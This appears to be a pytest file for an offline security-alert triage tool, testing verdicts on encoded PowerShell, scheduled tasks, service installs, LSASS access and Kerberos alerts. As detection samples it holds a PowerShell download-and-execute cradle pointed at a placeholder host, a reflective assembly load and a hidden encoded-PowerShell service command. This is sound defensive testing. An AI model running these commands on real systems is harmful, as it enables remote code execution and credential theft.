"""Offline rules added after reading the public train split (docs/evaluation.md, C1 to C8)."""

import base64
import json

import pytest

from triage import knowledge, offline
from triage.normalize import normalize

KB = knowledge.load()


def sigma(title, tags, **event):
    return normalize({"id": "t", "rule": {"title": title, "tags": tags}, "event": event})


def enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def test_event_host_wins_over_the_forwarding_collector():
    a = sigma("x", [], Hostname="WS05.corp.local", host="wec.internal")
    assert a.host == "WS05.corp.local"


def test_security_event_field_names_are_read():
    a = sigma("x", [], NewProcessName="C:\\x.exe", ParentProcessName="C:\\p.exe", SubjectUserName="bob")
    assert (a.process, a.parent_process, a.user) == ("C:\\x.exe", "C:\\p.exe", "bob")


def test_powershell_is_decoded():
    assert offline.decode_powershell(f"powershell -NoP -enc {enc('whoami')}") == "whoami"
    assert offline.decode_powershell("powershell -File x.ps1") is None
    assert offline.decode_powershell("powershell -enc !!!notbase64!!!") is None  # not a base64 argument


def test_undecodable_encoded_command_is_suspicious():
    a = sigma("Encoded PowerShell", ["attack.t1059.001"], CommandLine="powershell -enc QUJDREVGRw==")  # 7 bytes: not UTF-16
    assert "encoded PowerShell that does not decode" in offline.escalators(a)


@pytest.mark.parametrize(
    "script, suspicious",
    [
        ("IEX (New-Object Net.WebClient).DownloadString('http://x/a')", True),
        ("[Reflection.Assembly]::Load($b)", True),
        ("(Get-WmiObject Win32_OperatingSystem).LastBootUpTime", False),
    ],
)
def test_encoded_powershell_is_judged_by_its_script(script, suspicious):
    a = sigma(
        "Encoded PowerShell", ["attack.t1059.001"], Image="C:\\powershell.exe", CommandLine=f"powershell -enc {enc(script)}"
    )
    verdict = offline.triage(a, KB).verdict
    assert (verdict == "true_positive") is suspicious


def test_hidden_window_is_an_escalator():
    a = sigma("PS", ["attack.t1059.001"], CommandLine="powershell -noP -sta -w 1 -c whoami")
    assert "PowerShell started with a hidden window" in offline.escalators(a)


def test_builtin_task_by_computer_account_is_benign_but_user_task_with_shell_is_not():
    builtin = sigma(
        "Scheduled task created",
        ["attack.t1053.005"],
        EventID=4702,
        SubjectUserName="WS05$",
        TaskName="\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
    )
    assert offline.triage(builtin, KB).verdict == "benign"
    xml = (
        "&lt;Exec&gt;&lt;Command&gt;C:\\Windows\\System32\\cmd.exe&lt;/Command&gt;&lt;/Exec&gt;"
        "&lt;UserId&gt;S-1-5-18&lt;/UserId&gt;"
    )
    user_task = sigma(
        "Scheduled task created", ["attack.t1053.005"], EventID=4698, SubjectUserName="bob", TaskName="\\Updater", TaskContent=xml
    )
    result = offline.triage(user_task, KB)
    assert result.verdict == "true_positive"
    assert "scheduled task set to run as SYSTEM" in result.reasoning


def test_masqueraded_task_path_by_a_user_is_not_closed():
    a = sigma(
        "Scheduled task created",
        ["attack.t1053.005"],
        EventID=4698,
        SubjectUserName="bob",
        TaskName="\\Microsoft\\Windows\\SoftwareProtectionPlatform\\EventCacheManager",
    )
    assert offline.triage(a, KB).verdict != "benign"


@pytest.mark.parametrize(
    "event, verdict",
    [
        (
            {
                "ServiceName": "CDPUserSvc_1138c4",
                "SubjectUserName": "WS05$",
                "ServiceFileName": "C:\\windows\\system32\\svchost.exe -k X",
            },
            "benign",
        ),
        ({"ServiceName": "nxlog", "ImagePath": '"C:\\Program Files (x86)\\nxlog\\nxlog.exe" -c x.conf'}, "benign"),
        (
            {"ServiceName": "Updater", "ServiceFileName": "%COMSPEC% /C start /b powershell -noP -sta -w 1 -enc AAAA"},
            "true_positive",
        ),
        ({"ServiceName": "evil", "ImagePath": "C:\\Users\\Public\\svc.exe"}, "needs_review"),
    ],
)
def test_service_installs(event, verdict):
    a = sigma("New service installed", ["attack.persistence", "attack.t1543.003"], EventID=7045, **event)
    assert offline.triage(a, KB).verdict == verdict


@pytest.mark.parametrize(
    "source, access, verdict",
    [
        ("C:\\windows\\system32\\csrss.exe", "0x1fffff", "benign"),
        ("C:\\Windows\\system32\\wbem\\wmiprvse.exe", "0x1410", "benign"),
        ("C:\\Windows\\system32\\wbem\\wmiprvse.exe", "0x1fffff", "true_positive"),
        ("C:\\Users\\x\\AppData\\Local\\Temp\\csrss.exe", "0x1fffff", "true_positive"),  # wrong folder
        ("C:\\Windows\\System32\\rundll32.exe", "0x1410", "true_positive"),
    ],
)
def test_lsass_access(source, access, verdict):
    a = sigma(
        "LSASS access",
        ["attack.t1003.001"],
        SourceImage=source,
        TargetImage="C:\\Windows\\system32\\lsass.exe",
        GrantedAccess=access,
    )
    assert offline.triage(a, KB).verdict == verdict


def test_rc4_ticket_for_a_computer_account_is_benign():
    a = sigma(
        "RC4 ticket",
        ["attack.t1558.003"],
        EventID=4769,
        TargetUserName="DC1$@CORP",
        ServiceName="DC1$",
        TicketEncryptionType="0x17",
    )
    assert offline.triage(a, KB).verdict == "benign"
    a = sigma(
        "RC4 ticket",
        ["attack.t1558.003"],
        EventID=4769,
        TargetUserName="bob@CORP",
        ServiceName="svc_sql",
        TicketEncryptionType="0x17",
    )
    assert offline.triage(a, KB).verdict == "true_positive"


def test_keywords_match_whole_tokens_only():
    a = normalize({"@timestamp": "x", "rule": {"name": "odd"}, "user": {"name": "S-1-5-21-1-2-3-1104"}})
    assert all(t.id != "T1070.001" for t in knowledge.retrieve(a, KB))


def test_context_can_be_loaded_from_a_file(tmp_path, monkeypatch):
    path = tmp_path / "ctx.json"
    path.write_text(json.dumps({"domain_controllers": ["MORDORDC"], "trusted_parents": ["PDQDeploy"]}))
    monkeypatch.setenv("TRIAGE_CONTEXT", str(path))
    ctx = offline.Context.default()
    assert ctx.domain_controllers == {"MORDORDC"} and ctx.trusted_parents == ("pdqdeploy",)
    a = sigma("DCSync", ["attack.t1003.006"], Computer="MORDORDC.corp.local", SubjectUserName="MORDORDC$", Properties="1131f6aa")
    assert offline.triage(a, KB).verdict == "benign"


def test_trusted_parent_must_be_the_exact_executable_name():
    from triage.offline import _basename

    assert _basename(r"C:\Windows\CCM\CcmExec.exe") == "ccmexec.exe"
    assert _basename("/usr/bin/ansible-playbook") == "ansible-playbook"
    ctx = offline.Context()
    # A look-alike name that only contains a trusted one must not be trusted.
    assert _basename(r"C:\Users\Public\sccm-helper.exe") not in ctx.trusted_parents
    assert _basename(r"C:\Temp\notmsiexec.exe") not in ctx.trusted_parents
